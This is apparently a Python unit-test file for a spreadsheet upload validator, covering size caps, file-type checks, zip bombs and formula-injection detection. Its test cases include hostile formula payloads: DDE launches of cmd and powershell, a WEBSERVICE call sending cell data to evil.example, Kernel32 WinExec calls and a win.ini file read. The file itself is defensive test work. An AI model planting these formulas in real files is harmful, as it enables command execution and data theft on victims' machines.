"""Unit tests for synchronous upload validation and header/formula sanitization (T014)."""

import io
import time
import zipfile
from typing import Any

import pytest
from fastapi import UploadFile
from openpyxl import Workbook

from app.core.config import get_settings
from app.core.exceptions import AppError
from app.services.file_validator import (
    UPLOAD_CHUNK_BYTES,
    is_dangerous_xlsx_formula,
    is_formula_injection,
    max_upload_bytes,
    neutralize_formula_value,
    sanitize_filename,
    sanitize_headers,
    validate_uploaded_spreadsheet,
)

VALID_CSV = b"invoice_id,vendor,amount\nINV-001,Acme,125.50\nINV-002,Globex,-80.00\n"
LARGE_CAP = 1 << 30


def xlsx_bytes(rows: list[list[Any]] | None = None) -> bytes:
    workbook = Workbook()
    sheet = workbook.active
    for row in rows or [["invoice_id", "amount"], ["INV-001", 125.5]]:
        sheet.append(row)
    buffer = io.BytesIO()
    workbook.save(buffer)
    return buffer.getvalue()


def zip_bytes(members: dict[str, bytes]) -> bytes:
    buffer = io.BytesIO()
    with zipfile.ZipFile(buffer, "w", compression=zipfile.ZIP_DEFLATED) as archive:
        for name, data in members.items():
            archive.writestr(name, data)
    return buffer.getvalue()


def make_upload(content: bytes, filename: str | None = "ledger.csv") -> UploadFile:
    return UploadFile(io.BytesIO(content), filename=filename)


async def validate(
    content: bytes,
    filename: str | None = "ledger.csv",
    *,
    max_bytes: int = LARGE_CAP,
    max_uncompressed_bytes: int = LARGE_CAP,
) -> Any:
    return await validate_uploaded_spreadsheet(
        make_upload(content, filename),
        max_bytes=max_bytes,
        max_uncompressed_bytes=max_uncompressed_bytes,
    )


async def assert_rejected(
    content: bytes,
    filename: str | None = "ledger.csv",
    *,
    status_code: int = 422,
    error_code: str = "AUDIT_FILE_INVALID",
    **limits: int,
) -> None:
    with pytest.raises(AppError) as caught:
        await validate(content, filename, **limits)
    assert caught.value.status_code == status_code
    assert caught.value.error_code == error_code


# --- Tiered size limits ------------------------------------------------------------------------


def test_demo_users_get_the_5_mb_cap_and_standard_users_the_25_mb_cap() -> None:
    settings = get_settings()

    assert max_upload_bytes(settings, is_demo=True) == 5_242_880
    assert max_upload_bytes(settings, is_demo=False) == 26_214_400


def test_uploads_are_read_in_64_kib_chunks() -> None:
    assert UPLOAD_CHUNK_BYTES == 64 * 1024


async def test_a_file_exactly_at_the_cap_is_accepted() -> None:
    result = await validate(VALID_CSV, max_bytes=len(VALID_CSV))

    assert result.size_bytes == len(VALID_CSV)
    assert result.content == VALID_CSV


async def test_a_file_one_byte_over_the_cap_is_too_large() -> None:
    await assert_rejected(
        VALID_CSV,
        max_bytes=len(VALID_CSV) - 1,
        status_code=413,
        error_code="AUDIT_FILE_TOO_LARGE",
    )


class EndlessStream(io.RawIOBase):
    """A file that never ends: reading it whole would never return."""

    def readable(self) -> bool:
        return True

    def readinto(self, buffer: Any) -> int:
        buffer[:] = b"a" * len(buffer)
        return len(buffer)


async def test_reading_stops_once_the_cap_is_exceeded() -> None:
    upload = UploadFile(io.BufferedReader(EndlessStream()), filename="ledger.csv")

    with pytest.raises(AppError) as caught:
        await validate_uploaded_spreadsheet(
            upload, max_bytes=3 * UPLOAD_CHUNK_BYTES, max_uncompressed_bytes=LARGE_CAP
        )

    assert caught.value.status_code == 413


async def test_an_empty_file_is_invalid() -> None:
    await assert_rejected(b"")


# --- File name and extension -------------------------------------------------------------------


@pytest.mark.parametrize("filename", ["ledger.txt", "ledger.xls", "ledger", "ledger.csv.exe", None])
async def test_only_csv_and_xlsx_extensions_are_accepted(filename: str | None) -> None:
    await assert_rejected(VALID_CSV, filename)


async def test_the_extension_check_ignores_case() -> None:
    result = await validate(VALID_CSV, "LEDGER.CSV")

    assert result.file_format == "CSV"


@pytest.mark.parametrize(
    ("raw", "expected"),
    [
        ("ledger.csv", "ledger.csv"),
        ("../../etc/ledger.csv", "ledger.csv"),
        ("C:\\Users\\analyst\\Q3 Ledger.xlsx", "Q3 Ledger.xlsx"),
        ("  led\x00ger\r\n.csv  ", "ledger.csv"),
    ],
)
def test_sanitize_filename_keeps_a_clean_basename(raw: str, expected: str) -> None:
    assert sanitize_filename(raw) == expected


def test_sanitize_filename_truncates_to_255_characters_keeping_the_extension() -> None:
    name = sanitize_filename("a" * 400 + ".xlsx")

    assert len(name) == 255
    assert name.endswith(".xlsx")


async def test_the_validated_upload_carries_the_sanitized_filename() -> None:
    result = await validate(VALID_CSV, "../reports/ledger.csv")

    assert result.filename == "ledger.csv"


# --- CSV magic bytes ---------------------------------------------------------------------------


async def test_a_plain_csv_is_accepted() -> None:
    result = await validate(VALID_CSV)

    assert result.file_format == "CSV"


@pytest.mark.parametrize(
    "content",
    [
        pytest.param(b"invoice,amount\r\nA-1,\t10\r\n", id="crlf-and-tabs"),
        pytest.param(b"\xef\xbb\xbfinvoice,amount\nA-1,10\n", id="utf8-bom"),
        pytest.param("vendor,amount\nCaf\u00e9,10\n".encode("latin-1"), id="latin-1"),
        pytest.param(b"\n\ninvoice,amount\n\nA-1,10", id="blank-lines-no-final-newline"),
    ],
)
async def test_text_csv_variants_are_accepted(content: bytes) -> None:
    result = await validate(content)

    assert result.file_format == "CSV"


@pytest.mark.parametrize(
    "content",
    [
        pytest.param(b"MZ\x90\x00\x03\x00\x00\x00\x04\x00", id="windows-pe"),
        pytest.param(b"\x7fELF\x02\x01\x01\x00", id="linux-elf"),
        pytest.param(b"%PDF-1.7\n%\xe2\xe3\xcf\xd3\n", id="pdf"),
        pytest.param(b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\x00" * 8, id="ole2-xls"),
        pytest.param(b"\x89PNG\r\n\x1a\n", id="png"),
        pytest.param(b"\xff\xd8\xff\xe0\x00\x10JFIF", id="jpeg"),
        pytest.param(b"invoice,amount\nA-1,10\x00\n", id="nul-byte"),
        pytest.param(b"invoice,amount\nA-1,\x0110\n", id="control-byte"),
        pytest.param(b"invoice,amount\nA-1,\x1b[31m10\n", id="escape-byte"),
        pytest.param("invoice,amount\nA-1,10\n".encode("utf-16"), id="utf-16"),
    ],
)
async def test_binary_content_disguised_as_csv_is_invalid(content: bytes) -> None:
    await assert_rejected(content, "ledger.csv")


async def test_a_zip_container_named_csv_is_invalid() -> None:
    await assert_rejected(xlsx_bytes(), "ledger.csv")


@pytest.mark.parametrize(
    "content",
    [
        pytest.param(b"invoice,amount\n", id="header-only"),
        pytest.param(b"invoice,amount", id="header-no-newline"),
        pytest.param(b"\n \r\n\t\n", id="whitespace-only"),
    ],
)
async def test_a_csv_needs_a_header_line_and_a_data_row(content: bytes) -> None:
    await assert_rejected(content)


# --- XLSX container and decompression bomb ------------------------------------------------------


async def test_a_real_workbook_is_accepted() -> None:
    content = xlsx_bytes()

    result = await validate(content, "ledger.xlsx")

    assert result.file_format == "XLSX"
    assert result.content == content


async def test_csv_text_named_xlsx_is_invalid() -> None:
    await assert_rejected(VALID_CSV, "ledger.xlsx")


async def test_a_corrupted_zip_is_invalid() -> None:
    await assert_rejected(b"PK\x03\x04" + b"\x14\x00corrupted central directory", "ledger.xlsx")


async def test_a_zip_without_ooxml_content_types_is_invalid() -> None:
    content = zip_bytes({"xl/worksheets/sheet1.xml": b"<worksheet/>"})

    await assert_rejected(content, "ledger.xlsx")


async def test_an_ooxml_package_without_worksheets_is_invalid() -> None:
    # A .docx renamed to .xlsx: valid OOXML, but no workbook sheets.
    content = zip_bytes({"[Content_Types].xml": b"<Types/>", "word/document.xml": b"<document/>"})

    await assert_rejected(content, "ledger.xlsx")


async def test_an_ole2_xls_named_xlsx_is_invalid() -> None:
    await assert_rejected(b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\x00" * 64, "ledger.xlsx")


def uncompressed_size(content: bytes) -> int:
    with zipfile.ZipFile(io.BytesIO(content)) as archive:
        return sum(info.file_size for info in archive.infolist())


async def test_a_workbook_exactly_at_the_uncompressed_cap_is_accepted() -> None:
    content = xlsx_bytes()

    result = await validate(
        content, "ledger.xlsx", max_uncompressed_bytes=uncompressed_size(content)
    )

    assert result.file_format == "XLSX"


async def test_a_workbook_over_the_uncompressed_cap_is_rejected_as_a_bomb() -> None:
    content = xlsx_bytes()

    await assert_rejected(
        content, "ledger.xlsx", max_uncompressed_bytes=uncompressed_size(content) - 1
    )


async def test_a_highly_compressible_member_counts_at_its_uncompressed_size() -> None:
    content = zip_bytes(
        {
            "[Content_Types].xml": b"<Types/>",
            "xl/workbook.xml": b"<workbook/>",
            "xl/worksheets/sheet1.xml": b"<worksheet>" + b" " * 2_000_000 + b"</worksheet>",
        }
    )
    assert len(content) < 100_000

    await assert_rejected(content, "ledger.xlsx", max_uncompressed_bytes=1_000_000)


def test_the_default_uncompressed_cap_is_250_mib() -> None:
    assert get_settings().MAX_XLSX_UNCOMPRESSED_BYTES == 250 * 1024 * 1024


# --- Header normalization and deduplication ----------------------------------------------------


@pytest.mark.parametrize(
    ("raw", "expected"),
    [
        (["Unnamed: 0", "amount"], ["column_1", "amount"]),
        (["invoice", "Unnamed: 1", "Unnamed:2"], ["invoice", "column_2", "column_3"]),
        (["", "   ", None, float("nan")], ["column_1", "column_2", "column_3", "column_4"]),
        (["  Invoice \t\n ID  ", "Amount\x00\x07Due"], ["Invoice ID", "Amount Due"]),
        ([2024, 1.5, True], ["2024", "1.5", "True"]),
    ],
)
def test_headers_are_trimmed_collapsed_and_given_fallback_names(
    raw: list[object], expected: list[str]
) -> None:
    assert sanitize_headers(raw) == expected


@pytest.mark.parametrize(
    ("raw", "expected"),
    [
        (["Amount", "Amount"], ["Amount", "Amount_2"]),
        (["Amount", "Amount", "Amount"], ["Amount", "Amount_2", "Amount_3"]),
        (["Amount", "Amount_2", "Amount"], ["Amount", "Amount_2", "Amount_3"]),
        (["Amount", "Amount", "Amount_2"], ["Amount", "Amount_2", "Amount_2_2"]),
        (["", "column_1"], ["column_1", "column_1_2"]),
        (["Amount", "amount"], ["Amount", "amount"]),
    ],
)
def test_duplicate_headers_are_disambiguated_deterministically(
    raw: list[object], expected: list[str]
) -> None:
    assert sanitize_headers(raw) == expected


def test_formula_headers_are_neutralized() -> None:
    assert sanitize_headers(["=SUM(A1:A9)", " @cmd", "-125.50"]) == [
        "'=SUM(A1:A9)",
        "'@cmd",
        "-125.50",
    ]


def test_headers_fit_the_255_character_column_name() -> None:
    headers = sanitize_headers(["x" * 300, "x" * 300])

    assert [len(header) for header in headers] == [255, 255]
    assert headers[1].endswith("_2")
    assert headers[0] != headers[1]


# --- Formula injection -------------------------------------------------------------------------


@pytest.mark.parametrize(
    "value",
    [
        "=1+1",
        "+cmd",
        "-2+3",
        "-2+3+cmd|' /C calc'!A0",
        "@SUM(1+1)",
        "@SUM(A1)",
        '=HYPERLINK("http://evil")',
        "  =1+1",
        "\t=1+1",
        "\r\n@SUM(A1)",
        "\n+cmd",
        "--125",
        "- -125",
        "- cmd",
        "+ A1",
        "- 125+cmd",
        "=",
        "@",
    ],
)
def test_formula_triggers_are_detected(value: str) -> None:
    assert is_formula_injection(value) is True


# GAAP/IFRS zero-balance placeholders and signed amounts written with a space after the sign
# (domain.md, "Formula Injection vs. Ledger Balances").
LEDGER_PLACEHOLDERS_AND_SPACED_SIGNED_NUMBERS = [
    "-",
    "+",
    " - ",
    "-   ",
    "\t+\t",
    "- 125",
    "- 125.50",
    "+ 42.00",
    "-   $1,200.00",
    " + 12.5% ",
]


@pytest.mark.parametrize("value", LEDGER_PLACEHOLDERS_AND_SPACED_SIGNED_NUMBERS)
def test_ledger_placeholders_and_spaced_signed_numbers_are_not_formula_injection(
    value: str,
) -> None:
    assert is_formula_injection(value) is False


@pytest.mark.parametrize("value", LEDGER_PLACEHOLDERS_AND_SPACED_SIGNED_NUMBERS)
def test_ledger_placeholders_and_spaced_signed_numbers_are_not_escaped(value: str) -> None:
    assert neutralize_formula_value(value) == value


def test_a_lone_dash_header_is_kept_as_is() -> None:
    assert sanitize_headers(["-", "+ 1"]) == ["-", "+ 1"]


@pytest.mark.parametrize(
    "value",
    [
        "-125.50",
        "-$1,200.00",
        "+12.5%",
        "-450.25",
        "+1,234,567",
        "-0.5",
        "-.5",
        "-1.5e3",
        "-\u20ac99.99",
        " -125.50 ",
        "Amount",
        "a=b",
        "",
        "   ",
    ],
)
def test_plain_text_and_signed_numbers_are_not_formula_injection(value: str) -> None:
    assert is_formula_injection(value) is False


@pytest.mark.parametrize(
    "value",
    [
        "-1.245,80",
        "- 1.245,80",
        "-R$ 1.245,80",
        "-R$\u00a01.245,80",
        "- R$1.245,80",
        "+12,5%",
        "-,50",
        "-1.234.567",
        "-1,5e3",
        "R$ -1.245,80",
    ],
)
def test_a_signed_brazilian_number_is_not_a_formula(value: str) -> None:
    assert is_formula_injection(value) is False
    assert neutralize_formula_value(value) == value


@pytest.mark.parametrize(
    "value",
    [
        "-1.245,80+A1",
        "-1.245,80|cmd",
        "-1,2,3",
        "-1.2.3",
        "-R$A1",
        "-R$-1",
        "+R$",
        "=1.245,80",
        "@1.245,80",
    ],
)
def test_a_payload_that_starts_like_a_brazilian_number_is_a_formula(value: str) -> None:
    assert is_formula_injection(value) is True
    assert neutralize_formula_value(value) == f"'{value}"


@pytest.mark.parametrize("value", [-125.5, 0, None, True])
def test_non_string_cells_are_never_formula_injection(value: object) -> None:
    assert is_formula_injection(value) is False


@pytest.mark.parametrize(
    ("value", "expected"),
    [
        ("=CMD|' /C calc'!A0", "'=CMD|' /C calc'!A0"),
        ("  @SUM(A1)", "'  @SUM(A1)"),
        ("-125.50", "-125.50"),
        ("-$1,200.00", "-$1,200.00"),
        ("Acme Corp", "Acme Corp"),
    ],
)
def test_neutralize_formula_value_prefixes_only_formula_triggers(value: str, expected: str) -> None:
    assert neutralize_formula_value(value) == expected


def test_many_identical_headers_are_disambiguated_in_linear_time() -> None:
    # A 5 MB CSV header of "a,a,a,..." has millions of columns; quadratic suffix probing
    # took 23 s for 20,000 of them.
    started = time.perf_counter()
    headers = sanitize_headers(["a"] * 50_000)
    elapsed = time.perf_counter() - started

    assert headers[:3] == ["a", "a_2", "a_3"]
    assert headers[-1] == "a_50000"
    assert len(set(headers)) == 50_000
    assert elapsed < 5


# --- Post-Phase 4 ruling 4 (T029a): dangerous vs. benign XLSX formulas ------------------------


@pytest.mark.parametrize(
    "formula",
    [
        pytest.param("=cmd|' /C calc'!A0", id="dde-cmd"),
        pytest.param(r"=MSEXCEL|'\..\..\Windows\System32\cmd.exe'!''", id="dde-msexcel"),
        pytest.param("=powershell|' -c iwr evil'!A1", id="dde-powershell"),
        pytest.param("@SUM(1+1)*cmd|' /C calc'!A0", id="at-dde"),
        pytest.param('=WEBSERVICE("https://evil.example/?d="&A1)', id="webservice"),
        pytest.param('=_xlfn.WEBSERVICE("x")', id="xlfn-webservice"),
        pytest.param('=FILTERXML(A1,"//a")', id="filterxml"),
        pytest.param('=HYPERLINK("https://evil.example","Click")', id="hyperlink"),
        pytest.param('=hyperlink("x")', id="lowercase-function"),
        pytest.param('=CALL("Kernel32","WinExec","JCJ","calc",0)', id="call"),
        pytest.param('=REGISTER.ID("Kernel32","WinExec")', id="register-id"),
        pytest.param('=EXEC("calc.exe")', id="exec"),
        pytest.param('=SYSTEM("calc")', id="system"),
        pytest.param('=SHELL("calc")', id="shell"),
        pytest.param('=RTD("prog.id",,"topic")', id="rtd"),
        pytest.param('=INFO("directory")', id="info"),
        pytest.param('=A1&"http://evil.example"', id="http"),
        pytest.param('="https://evil.example"', id="https"),
        pytest.param('="ftp://evil.example/x"', id="ftp"),
        pytest.param('="file:///C:/Windows/win.ini"', id="file"),
        pytest.param(r"='\\server\share\[book.xlsx]Sheet1'!A1", id="unc"),
        pytest.param("=[1]Sheet1!A1", id="external-workbook"),
        pytest.param(r"=SUM('C:\data\[ledger.xlsx]Q1'!B2:B9)", id="external-path"),
        # Feature 005 (T015): command words where they run, and remote-fetch / XLM functions.
        pytest.param("=cmd", id="command-after-prefix"),
        pytest.param("=  powershell -c iwr evil", id="command-after-prefix-and-spaces"),
        pytest.param("@msexe", id="command-after-at"),
        pytest.param("+sh -c id", id="command-after-plus"),
        pytest.param("=1+cmd!A0", id="command-with-bang"),
        pytest.param("=bash |' -c id'!A0", id="command-with-spaced-pipe"),
        pytest.param("""=VLOOKUP("cmd",A:B,2)&cmd|' /C calc'!A0""", id="literal-does-not-hide-dde"),
        pytest.param('=REGISTER("Kernel32","WinExec","JCJ")', id="register"),
        pytest.param('=register ("Kernel32","WinExec")', id="register-lowercase-spaced"),
        pytest.param("=IMAGE(A1)", id="image"),
        pytest.param('=_xlfn.IMAGE(A1,"alt")', id="xlfn-image"),
        pytest.param('=IMAGE("https://evil.example/p.png")', id="image-url"),
    ],
)
def test_dangerous_xlsx_formulas_are_detected(formula: str) -> None:
    assert is_dangerous_xlsx_formula(formula) is True


@pytest.mark.parametrize(
    "formula",
    [
        "=SUM(A1:A10)",
        "=A2*B2",
        "=ROUND(B2*1.2,2)",
        '=IF(B2>1000,"review","ok")',
        "=VLOOKUP(A2,Rates!A:B,2,FALSE)",
        "=Sheet2!B4",
        "='Q1 Ledger'!C7*2",
        "=AVERAGE(B2:B9)-MEDIAN(B2:B9)",
        '=COUNTIF(A:A,"INV-*")',
        "=SHELLFISH_TOTAL",  # a defined name, not a SHELL( call
        "=NETWORKDAYS(A2,B2)",
        # Feature 005 (T015): a command word inside a quoted string literal runs nothing.
        '=VLOOKUP("cmd", A:B, 2)',
        '=VLOOKUP("cmd",A:B,2)',
        '="sh -c id"',
        '=CONCAT("bash ",A1)',
        '=IF(A2="powershell","script","manual")',
        '=COUNTIF(A:A,"msexe")',
        '=IF(A2="say ""cmd"" twice","x","y")',  # an escaped quote inside the literal
        '=IF(A2="cmd!","x","y")',  # a DDE-looking `cmd!` that is only text
        "=sh_total+cmd_count",  # defined names that only contain a command word
        "=IMAGES_TOTAL",  # a defined name, not an IMAGE( call
        "=PREREGISTERED",
    ],
)
def test_benign_xlsx_formulas_are_not_dangerous(formula: str) -> None:
    assert is_dangerous_xlsx_formula(formula) is False


@pytest.mark.parametrize("value", [None, 12, 1.5, True, "plain text", "http://example.com"])
def test_values_without_a_formula_trigger_are_never_dangerous(value: object) -> None:
    assert is_dangerous_xlsx_formula(value) is False


# --- Structured references: a `[` that stays in the workbook (design 2026-12-24) ---------------


@pytest.mark.parametrize(
    "formula",
    [
        # As Excel 16 stores them.
        "=SUM(Table1[Amount])",
        "=SUM(Table1[])",
        "=ROWS(Table1[#All])",
        "=SUM(Table1[#This Row])",
        "=Table1[[#This Row],[Amount]]*2",
        "=SUM(Table1[[#All],[Amount]])",
        "=COUNTA(Table1[[#Headers],[Jan]:[Feb]])",
        "=SUM(Table1[[#Data],[#Totals],[id]])",
        "=SUM(Table1[[Jan]:[Feb]])",
        "=SUM(Table1[ [ lead] ])",
        "=ROUND(Ledger[[#This Row],[amount_usd]]/SUM(Ledger[amount_usd]),4)",
        "=SUM(Vendas_2026.Q1[Preço (R$)],Vendas_2026.Q1[Nº])",
        "=SUM(Table1[Valor\r\nTotal])",
        "=SUM(Table1[Net '[USD']])",
        "=SUM(Table1[it''s'#1])",
        "=SUM(Table1[a@b])",
        '=SUM(Table1[q"uote])&"x"',
        "=SUM(Table1[x,y],Table1[bang!z],Table1[1])",
        # As a person types them, or another program stores them.
        "=SUM(Table1[@Amount])",
        "=[@Amount]*[@[Net Amount]]",
        "=SUM([@])",
        "=SUM([@[Jan]:[Feb]])",
        "=[[#This Row],[Amount]]+1",
        "=SUM(table1[[#this row],[Amount]])",
    ],
)
def test_structured_references_are_not_dangerous(formula: str) -> None:
    assert is_dangerous_xlsx_formula(formula) is False


@pytest.mark.parametrize(
    "formula",
    [
        '=TEXT(A2,"[h]:mm")',
        '=TEXT(A2,"[$-416]dd/mm/yyyy")',
        '=IF(A2="[x]",1,2)',
        '=IF(A2="say ""[x]"" twice",1,2)',
        '=TEXT(Table1[[#This Row],[Hours]],"[h]:mm")',
        '=INDIRECT_TOTAL&"[x]"',  # a defined name, not a call
    ],
)
def test_a_bracket_inside_a_string_literal_is_not_dangerous(formula: str) -> None:
    assert is_dangerous_xlsx_formula(formula) is False


@pytest.mark.parametrize(
    "formula",
    [
        # Another workbook, as Excel stores it and as a person types it.
        "='[1]Q1 Rates'!B2",
        "=SUM([1]!Rates[rate])",
        "=[1]!Rates",
        "=[book.xlsx]Sheet1!A1",
        "=SUM(Book.xlsx!Table1[Amount])",
        "=SUM('Book 1.xlsx'!Table1[Amount])",
        # Next to a structured reference or a literal, which must not hide it.
        "=SUM(Table1[Amount])+[1]Sheet1!A1",
        "=SUM(Table1[Amount])+'[1]Q 1'!A1",
        '=TEXT(A2,"[h]:mm")+[1]Sheet1!A1',
        '=IF(A1="""",[1]S!A1,"")',
        # A double quote in a sheet or column name opens no literal.
        '=\'a"b\'!A1+[1]Sheet1!A1&"x"',
        '=SUM(Table1[a"b])+[1]Sheet1!A1&"x"',
        # Shaped like a structured reference, but part of a link.
        "=[@book.xlsx]Sheet1!A1",
        "=[@book.xlsx]!Total",
        "=[@book].xlsx!Total",
        "=Table1[Amount]!A1",
        "='Q 1'Table1[Amount]",
        "=1.Table1[Amount]",
        "=Table1[Amount]Sheet1!A1",
        "=Table1[Amount]'Q 1'!A1",
        "='Table1[Amount]'!A1",
        "='[1]Table1[Amount]'!A1",
        r"='C:\data\Table1[x.xlsx] Q1'!A1",
        r"=C:\data\Table1[x.xlsx]",
        "=Table1[Amount][1]Sheet1!A1",
        "=Table1[[1]Sheet1!A1]",
        "=Table1[Amount'][1]Sheet1!A1",
        # Not a form Excel has.
        "=[Amount]",
        "=[1]",
        "=[[Jan]:[Feb]]",
        "=Table1[Amount",
        "=Table1[#Everything]",
        "=1Table[Amount]",
        # INDIRECT turns text into a reference.
        '=INDIRECT("[rates.xlsx]Q1!B2")',
        '=indirect ("["&A1&"]Q1!B2")',
        '=_xlfn.INDIRECT("[rates.xlsx]Q1!B2")',
        # An unclosed quote hides nothing.
        '="a"" & [1]S!A1',
        '="[1]S!A1""',
        # The other rules still read the whole formula.
        "=Table1[Amount]&cmd|'/C calc'!A0",
        '=HYPERLINK(Table1[Link],"[h]")',
        '=Table1[Amount]&"https://evil.example"',
        r'=Table1[Amount]&"\\server\share"',
    ],
)
def test_a_bracket_that_may_leave_the_workbook_is_dangerous(formula: str) -> None:
    assert is_dangerous_xlsx_formula(formula) is True


@pytest.mark.parametrize("formula", ['=\'a"b\'!A1+cmd!A0&"x"', '=SUM(Table1[a"b])+cmd!A0&"x"'])
def test_a_quote_in_a_name_does_not_hide_a_command_word(formula: str) -> None:
    assert is_dangerous_xlsx_formula(formula) is True


def test_hostile_formulas_are_classified_in_linear_time() -> None:
    size = 32_000  # an Excel cell holds 32,767 characters
    hostile = [
        "=" + "A" * size + "[",
        "=" + "T[a]+" * (size // 5) + "[",
        "=T[" + "a" * size,
        "=T[" + "[a]," * (size // 4),
        "=T[" + "[ " * (size // 2),
        "=T[" + " " * size + "[",
        "=T[[a]" + " " * size + "x",
        "=T[" + "'" * size,
        "=[@" + "[" * size,
        "=" + "a[" * (size // 2),
        "='" + "''" * (size // 2) + "[",
        '="' + '""' * (size // 2) + "[",
        "=" + "'\"" * (size // 2) + "[",
        '=[&"' + "a'" * (size // 2),
    ]
    started = time.perf_counter()
    for formula in hostile:
        is_dangerous_xlsx_formula(formula)

    assert time.perf_counter() - started < 1
